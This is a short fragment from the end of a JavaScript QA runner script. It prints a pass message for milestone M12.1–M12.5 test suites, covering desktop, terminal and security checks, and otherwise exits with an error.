    'M12.1–M12.5 Local Worker, Desktop, Screen/Input, Terminal/Coding & Security QA passed: 8/8 suites (0 live AI calls, 0 real OS mutations, 0 tokens).',
  );
}

main().catch((err) => {
  console.error('M12.1–M12.5 QA failed:', err);
  process.exit(1);
});
